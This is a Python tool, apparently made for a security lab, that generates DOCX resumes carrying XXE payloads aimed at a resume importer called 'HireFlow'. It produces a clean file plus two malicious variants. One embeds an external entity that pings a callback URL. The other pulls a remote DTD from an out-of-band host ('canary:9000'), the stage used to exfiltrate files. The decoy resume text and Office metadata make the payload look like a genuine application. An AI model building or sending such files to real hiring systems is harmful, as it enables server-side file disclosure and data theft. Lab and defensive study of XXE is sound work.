#!/usr/bin/env python3
"""Build clean and malicious DOCX resumes for the blind OOB XXE lab.

Examples:
    python build_xxe_docx.py --out clean.docx
    python build_xxe_docx.py --out probe.docx --ping-url http://canary:9000/ping/<token>
    python build_xxe_docx.py --out role.docx --dtd-url http://canary:9000/dtd/<token>

The DOCX is a normal ZIP package with the usual WordprocessingML parts. The
malicious variants add an internal DTD to word/document.xml.
"""

import argparse
import io
import zipfile
from xml.sax.saxutils import escape, quoteattr

DEFAULT_TEXT = (
    "Avery Walker — Senior Product Designer. "
    "Portfolio and design systems leader with eight years of B2B SaaS experience. "
    "Figma, research, prototyping, and design operations. "
    "Led a four-person team through a multi-brand redesign."
)

CONTENT_TYPES = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
  <Override PartName="/word/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.styles+xml"/>
  <Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/>
  <Override PartName="/docProps/app.xml" ContentType="application/vnd.openxmlformats-officedocument.extended-properties+xml"/>
</Types>
"""

ROOT_RELS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties" Target="docProps/core.xml"/>
  <Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/extended-properties" Target="docProps/app.xml"/>
</Relationships>
"""

DOCUMENT_RELS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>
</Relationships>
"""

STYLES_XML = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:styles xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:docDefaults>
    <w:rPrDefault>
      <w:rPr>
        <w:rFonts w:ascii="Calibri" w:hAnsi="Calibri"/>
        <w:sz w:val="22"/>
      </w:rPr>
    </w:rPrDefault>
  </w:docDefaults>
  <w:style w:type="paragraph" w:default="1" w:styleId="Normal">
    <w:name w:val="Normal"/>
    <w:qFormat/>
  </w:style>
  <w:style w:type="paragraph" w:styleId="Heading1">
    <w:name w:val="heading 1"/>
    <w:basedOn w:val="Normal"/>
    <w:qFormat/>
    <w:rPr><w:b/><w:sz w:val="32"/></w:rPr>
  </w:style>
</w:styles>
"""

CORE_XML = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/" xmlns:dcmitype="http://purl.org/dc/dcmitype/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <dc:title>Candidate resume</dc:title>
  <dc:creator>Northstar Talent</dc:creator>
  <cp:lastModifiedBy>HireFlow Importer</cp:lastModifiedBy>
  <dcterms:created xsi:type="dcterms:W3CDTF">2026-12-14T18:20:00Z</dcterms:created>
  <dcterms:modified xsi:type="dcterms:W3CDTF">2026-12-14T18:20:00Z</dcterms:modified>
</cp:coreProperties>
"""

APP_XML = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties" xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes">
  <Application>Microsoft Office Word</Application>
  <DocSecurity>0</DocSecurity>
  <ScaleCrop>false</ScaleCrop>
  <Company>Northstar Talent</Company>
  <LinksUpToDate>false</LinksUpToDate>
  <SharedDoc>false</SharedDoc>
  <HyperlinksChanged>false</HyperlinksChanged>
  <AppVersion>16.0000</AppVersion>
</Properties>
"""


def _paragraph(text, style=None):
    style_xml = f'<w:pPr><w:pStyle w:val="{style}"/></w:pPr>' if style else ""
    return (
        "<w:p>"
        f"{style_xml}"
        f'<w:r><w:t xml:space="preserve">{escape(text)}</w:t></w:r>'
        "</w:p>"
    )


def _document_xml(body_xml, doctype=""):
    return (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
        f"{doctype}"
        '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" '
        'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
        "<w:body>"
        f"{body_xml}"
        "<w:sectPr>"
        '<w:pgSz w:w="12240" w:h="15840"/>'
        '<w:pgMar w:top="1440" w:right="1440" w:bottom="1440" w:left="1440" '
        'w:header="720" w:footer="720" w:gutter="0"/>'
        "</w:sectPr>"
        "</w:body>"
        "</w:document>"
    )


def _normal_body(text):
    return (
        _paragraph("Candidate resume", style="Heading1")
        + _paragraph(text)
        + _paragraph("References available on request.")
    )


def build_docx(document_xml, *, title="Avery Walker — Senior Product Designer"):
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", compression=zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("[Content_Types].xml", CONTENT_TYPES)
        archive.writestr("_rels/.rels", ROOT_RELS)
        archive.writestr("docProps/core.xml", CORE_XML)
        archive.writestr("docProps/app.xml", APP_XML)
        archive.writestr("word/document.xml", document_xml)
        archive.writestr("word/styles.xml", STYLES_XML)
        archive.writestr("word/_rels/document.xml.rels", DOCUMENT_RELS)
    return buffer.getvalue()


def build_clean_docx(text=DEFAULT_TEXT):
    document_xml = _document_xml(_normal_body(text))
    return build_docx(document_xml)


def build_ping_docx(ping_url, text=DEFAULT_TEXT):
    doctype = (
        "<!DOCTYPE w:document [\n"
        f"  <!ENTITY canary SYSTEM {quoteattr(ping_url)}>\n"
        "]>\n"
    )
    body = (
        _paragraph("Candidate resume", style="Heading1")
        + _paragraph(text)
        + "<w:p><w:r><w:t>&canary;</w:t></w:r></w:p>"
        + _paragraph("References available on request.")
    )
    return build_docx(_document_xml(body, doctype=doctype))


def build_dtd_docx(dtd_url, text=DEFAULT_TEXT):
    doctype = (
        "<!DOCTYPE w:document [\n"
        f"  <!ENTITY % dtd SYSTEM {quoteattr(dtd_url)}>\n"
        "  %dtd;\n"
        "]>\n"
    )
    return build_docx(_document_xml(_normal_body(text), doctype=doctype))


def main():
    parser = argparse.ArgumentParser(description="Build a DOCX for the HireFlow XXE lab")
    parser.add_argument("--out", required=True, help="Output .docx path")
    parser.add_argument("--text", default=DEFAULT_TEXT, help="Resume text for the document body")
    group = parser.add_mutually_exclusive_group()
    group.add_argument("--ping-url", help="General entity callback URL")
    group.add_argument("--dtd-url", help="External DTD URL")
    args = parser.parse_args()

    if args.dtd_url:
        data = build_dtd_docx(args.dtd_url, text=args.text)
    elif args.ping_url:
        data = build_ping_docx(args.ping_url, text=args.text)
    else:
        data = build_clean_docx(text=args.text)

    with open(args.out, "wb") as handle:
        handle.write(data)
    print(f"wrote {args.out} ({len(data)} bytes)")


if __name__ == "__main__":
    main()
